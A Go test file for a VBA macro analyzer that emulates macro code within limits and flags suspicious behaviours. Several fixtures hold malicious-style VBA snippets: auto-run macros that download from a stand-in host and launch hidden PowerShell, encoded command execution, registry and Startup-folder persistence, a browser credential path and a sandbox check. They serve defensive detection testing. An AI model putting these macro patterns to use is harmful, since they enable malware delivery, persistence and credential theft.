package vba

import (
	"context"
	"strings"
	"testing"
)

// runModule executes code with the default limits and returns the machine so
// tests can inspect the resulting variable values and counters.
func runModule(t *testing.T, code string) *machine {
	t.Helper()
	limits := DefaultLimits()
	toks := lex(code, limits.Tokens)
	p := newParser(toks)
	top, procs, order := p.parseModule()
	m := newMachine(context.Background(), "Module1", procs, limits)
	m.execBlock(top)
	for _, pr := range order {
		if m.exhausted() {
			break
		}
		m.runEntry(pr)
	}
	return m
}

func wantVar(t *testing.T, m *machine, name, want string) {
	t.Helper()
	v, ok := m.lookup(name).single()
	if !ok || v != want {
		t.Fatalf("%s = %q (ok=%v), want %q", name, v, ok, want)
	}
}

func hasToken(m *machine, token string) bool {
	_, ok := m.findings[token]
	return ok
}

func tokensOf(m *machine) []string {
	out := make([]string, 0, len(m.order))
	for _, f := range m.order {
		out = append(out, f.Token)
	}
	return out
}

func TestClampLen(t *testing.T) {
	cases := []struct {
		n    int64
		max  int
		want int
	}{
		{-1, 10, 0}, {0, 10, 0}, {5, 10, 5}, {10, 10, 10}, {1 << 40, 10, 10},
	}
	for _, tc := range cases {
		if got := clampLen(tc.n, tc.max); got != tc.want {
			t.Errorf("clampLen(%d, %d) = %d, want %d", tc.n, tc.max, got, tc.want)
		}
	}
}

func TestSpaceAndStringBounded(t *testing.T) {
	m := runModule(t, `
x = Space(3) & String(2, "a")
`)
	wantVar(t, m, "x", "   aa")
}

func TestChrChain(t *testing.T) {
	m := runModule(t, `
x = Chr(65) & Chr(66) & ChrW(67)
`)
	wantVar(t, m, "x", "ABC")
	if m.obfuscations < 3 {
		t.Fatalf("obfuscations = %d, want >= 3", m.obfuscations)
	}
}

func TestStrReverseAndReplace(t *testing.T) {
	m := runModule(t, `
x = StrReverse("cba")
y = Replace("a-b-c", "-", "_")
`)
	wantVar(t, m, "x", "abc")
	wantVar(t, m, "y", "a_b_c")
}

func TestSplitJoin(t *testing.T) {
	m := runModule(t, `
a = Split("x,y,z", ",")
b = Join(a, "-")
`)
	wantVar(t, m, "b", "x-y-z")
}

func TestConstantLoopTerminates(t *testing.T) {
	m := runModule(t, `
n = 0
For i = 1 To 3
  n = n + 1
Next
`)
	wantVar(t, m, "n", "3")
	if m.loops != 3 {
		t.Fatalf("loops = %d, want 3", m.loops)
	}
}

func TestHugeLoopBounded(t *testing.T) {
	m := runModule(t, `
n = 0
For i = 1 To 100000000
  n = n + 1
Next
`)
	if m.loops > DefaultLimits().Loops {
		t.Fatalf("loops = %d exceeds limit", m.loops)
	}
	if v, ok := m.lookup("n").single(); !ok || v != "10000" {
		t.Fatalf("n = %q (ok=%v), want 10000", v, ok)
	}
	if !m.truncated {
		t.Fatal("expected truncation")
	}
}

func TestDoWhileConstant(t *testing.T) {
	m := runModule(t, `
i = 0
Do While i < 3
  i = i + 1
Loop
`)
	wantVar(t, m, "i", "3")
}

func TestRecursionCap(t *testing.T) {
	m := runModule(t, `
Function f(n)
  f = f(n + 1)
End Function
Call f(0)
`)
	if m.depth != 0 {
		t.Fatalf("depth leaked: %d", m.depth)
	}
	if !m.truncated {
		t.Fatal("expected the recursion cap to truncate")
	}
}

func TestDownloadExecuteTokens(t *testing.T) {
	m := runModule(t, `
Sub AutoOpen()
  Set http = CreateObject("MSXML2.XMLHTTP")
  http.Open "GET", "http://evil.example/payload.exe"
  http.Send
  Shell "powershell -nop -w hidden -c IEX"
End Sub
`)
	for _, token := range []string{TokenAutoExec, TokenDownload, TokenPowerShell, TokenDownloadExecute, TokenURL} {
		if !hasToken(m, token) {
			t.Errorf("missing %s in %v", token, tokensOf(m))
		}
	}
}

func TestBase64ReachesShell(t *testing.T) {
	m := runModule(t, `
Sub AutoOpen()
  b = Base64Decode("cG93ZXJzaGVsbA==")
  Shell "powershell -enc " & b
End Sub
`)
	for _, token := range []string{TokenEncoded, TokenEncodedExecute, TokenPowerShell} {
		if !hasToken(m, token) {
			t.Errorf("missing %s in %v", token, tokensOf(m))
		}
	}
}

func TestRegistryPersistence(t *testing.T) {
	m := runModule(t, `
Sub AutoOpen()
  Set sh = CreateObject("WScript.Shell")
  sh.RegWrite "HKCU\Software\Microsoft\Windows\CurrentVersion\Run\x", "cmd /c calc"
End Sub
`)
	if !hasToken(m, TokenRegistryRun) {
		t.Fatalf("missing registry token in %v", tokensOf(m))
	}
}

func TestStartupFileWrite(t *testing.T) {
	m := runModule(t, `
Sub AutoOpen()
  Set fso = CreateObject("Scripting.FileSystemObject")
  fso.CreateTextFile "C:\Users\a\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.vbs", True
End Sub
`)
	if !hasToken(m, TokenFileWriteStartup) {
		t.Fatalf("missing startup token in %v", tokensOf(m))
	}
}

func TestCredentialAccess(t *testing.T) {
	m := runModule(t, `
Sub Steal()
  p = "C:\Users\a\AppData\Local\Google\Chrome\User Data\Default\Login Data"
End Sub
`)
	if !hasToken(m, TokenCredentialAccess) {
		t.Fatalf("missing credential token in %v", tokensOf(m))
	}
}

func TestSandboxEvasion(t *testing.T) {
	m := runModule(t, `
Sub Check()
  If InStr(LCase(Environ("PATH")), "sbiedll") > 0 Then Exit Sub
End Sub
`)
	for _, token := range []string{TokenSandboxEvasion, TokenEnviron} {
		if !hasToken(m, token) {
			t.Errorf("missing %s in %v", token, tokensOf(m))
		}
	}
}

func TestWithBlockAndMemberCall(t *testing.T) {
	m := runModule(t, `
Sub AutoOpen()
  With CreateObject("WScript.Shell")
    .Run "cmd /c calc"
  End With
End Sub
`)
	if !hasToken(m, TokenCmd) {
		t.Fatalf("missing cmd token in %v", tokensOf(m))
	}
}

func TestSelectCase(t *testing.T) {
	m := runModule(t, `
x = ""
Select Case 2
Case 1
  x = "one"
Case 2
  x = "two"
Case Else
  x = "other"
End Select
`)
	wantVar(t, m, "x", "two")
}

func TestLineContinuationAndComments(t *testing.T) {
	m := runModule(t, `
x = "a" & _
    "b" ' trailing comment
Rem full-line comment
y = "c"
`)
	wantVar(t, m, "x", "ab")
	wantVar(t, m, "y", "c")
}

func TestHexOctalAndSuffixes(t *testing.T) {
	m := runModule(t, `
a = &H10
b = &O10
c = 5%
d = a + b + c
`)
	wantVar(t, m, "d", "29")
}

func TestMalformedModulesDoNotPanic(t *testing.T) {
	cases := []string{
		"",
		"\x00\x01\x02",
		"Sub",
		"If Then Else",
		"For Without Next",
		"x = ((",
		strings.Repeat("(", 5000),
		"x = \"" + strings.Repeat("a", 200000) + "\"",
		"Do\nLoop",
		"Function f(\n",
	}
	for i, code := range cases {
		res := Analyze(context.Background(), []Module{{Name: "m", Code: code}})
		if res.Modules != 1 {
			t.Fatalf("case %d: modules = %d", i, res.Modules)
		}
	}
}

func TestAnalyzeRecoversPerModule(t *testing.T) {
	res := Analyze(context.Background(), []Module{
		{Name: "bad", Code: strings.Repeat("If ", 100000)},
		{Name: "good", Code: `x = Chr(65)`},
	})
	if res.Modules != 2 {
		t.Fatalf("modules = %d", res.Modules)
	}
}

func TestCancelledContext(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	res := Analyze(ctx, []Module{{Name: "m", Code: "x = 1"}})
	if res.Modules != 0 {
		t.Fatalf("modules = %d, want 0 for cancelled context", res.Modules)
	}
}

func TestStringBudget(t *testing.T) {
	limits := DefaultLimits()
	limits.TotalStringBytes = 32
	toks := lex(`a = "12345678901234567890" & "12345678901234567890" & "12345678901234567890"`, limits.Tokens)
	p := newParser(toks)
	top, procs, order := p.parseModule()
	m := newMachine(context.Background(), "m", procs, limits)
	m.execBlock(top)
	for _, pr := range order {
		m.runEntry(pr)
	}
	if !m.truncated {
		t.Fatal("expected the string budget to truncate")
	}
}

func TestArrayLimit(t *testing.T) {
	limits := DefaultLimits()
	limits.Array = 4
	toks := lex(`a = Split("1,2,3,4,5,6", ",")`, limits.Tokens)
	p := newParser(toks)
	top, procs, _ := p.parseModule()
	m := newMachine(context.Background(), "m", procs, limits)
	m.execBlock(top)
	v := m.lookup("a")
	if !v.IsArray || len(v.Array) != 4 {
		t.Fatalf("array = %+v, want 4 elements", v)
	}
}

func FuzzAnalyze(f *testing.F) {
	seeds := []string{
		"",
		"Sub AutoOpen()\nShell \"cmd /c calc\"\nEnd Sub",
		"x = Chr(65) & StrReverse(\"ab\")",
		"Do While True\nLoop",
		"Function f(n)\nf = f(n+1)\nEnd Function",
		"x = \"\"\"quoted\"\"\"",
		"&HFF &O777 1.5E3",
	}
	for _, s := range seeds {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, code string) {
		if len(code) > 1<<20 {
			t.Skip()
		}
		res := Analyze(context.Background(), []Module{{Name: "fuzz", Code: code}})
		if res.Modules != 1 {
			t.Fatalf("modules = %d", res.Modules)
		}
	})
}

func TestCompositeRequiresSameCallGraph(t *testing.T) {
	m := runModule(t, `
Sub DownloadOnly()
  Set h = CreateObject("MSXML2.XMLHTTP")
  h.Open "GET", "http://evil.example/x"
End Sub
Sub RunOnly()
  Shell "cmd /c calc"
End Sub
`)
	if hasToken(m, TokenDownloadExecute) {
		t.Fatalf("composite emitted across unrelated procedures: %v", tokensOf(m))
	}
}

func TestCompositeThroughUserFunction(t *testing.T) {
	m := runModule(t, `
Sub AutoOpen()
  Fetch
  Shell "powershell -c IEX"
End Sub
Sub Fetch()
  Set h = CreateObject("MSXML2.XMLHTTP")
  h.Open "GET", "http://evil.example/x"
End Sub
`)
	if !hasToken(m, TokenDownloadExecute) {
		t.Fatalf("missing composite through call graph: %v", tokensOf(m))
	}
}

func TestGoToStops(t *testing.T) {
	m := runModule(t, `
Sub S()
  GoTo skip
  Shell "cmd /c calc"
skip:
  Shell "powershell -c IEX"
End Sub
`)
	if hasToken(m, TokenCmd) {
		t.Fatalf("statement after GoTo executed: %v", tokensOf(m))
	}
}

func TestOnErrorResumeNext(t *testing.T) {
	m := runModule(t, `
Sub S()
  On Error Resume Next
  x = 1 / 0
  Shell "cmd /c whoami"
End Sub
`)
	if !hasToken(m, TokenCmd) {
		t.Fatalf("code after On Error Resume Next not executed: %v", tokensOf(m))
	}
}

func TestHexDecoderNamed(t *testing.T) {
	m := runModule(t, `
x = HexToString("636D64202F632063616C63")
`)
	wantVar(t, m, "x", "cmd /c calc")
	if !hasToken(m, TokenEncoded) {
		t.Fatalf("missing encoded token: %v", tokensOf(m))
	}
}

func TestObfuscationToken(t *testing.T) {
	m := runModule(t, `
x = Chr(1) & Chr(2) & Chr(3)
y = StrReverse("abc")
z = Replace("a", "a", "b")
`)
	if m.obfuscations < 4 {
		t.Fatalf("obfuscations = %d", m.obfuscations)
	}
	if !hasToken(m, TokenObfuscation) {
		t.Fatalf("missing obfuscation token: %v", tokensOf(m))
	}
}

func TestForEachAndArray(t *testing.T) {
	m := runModule(t, `
n = 0
For Each v In Split("a,b,c", ",")
  n = n + 1
Next
`)
	wantVar(t, m, "n", "3")
}

func TestWithStack(t *testing.T) {
	m := runModule(t, `
Sub S()
  With CreateObject("WScript.Shell")
    .Run "cmd /c calc"
  End With
End Sub
`)
	if !hasToken(m, TokenCmd) {
		t.Fatalf("with-stack call not classified: %v", tokensOf(m))
	}
}

func TestLineNumbers(t *testing.T) {
	m := runModule(t, "Sub S()\n\n  Shell \"cmd /c calc\"\nEnd Sub\n")
	if !hasToken(m, TokenCmd) {
		t.Fatal("missing cmd")
	}
	if m.findings[TokenCmd].Line != 3 {
		t.Fatalf("line = %d, want 3", m.findings[TokenCmd].Line)
	}
	if m.findings[TokenCmd].Module != "Module1" {
		t.Fatalf("module = %q", m.findings[TokenCmd].Module)
	}
}
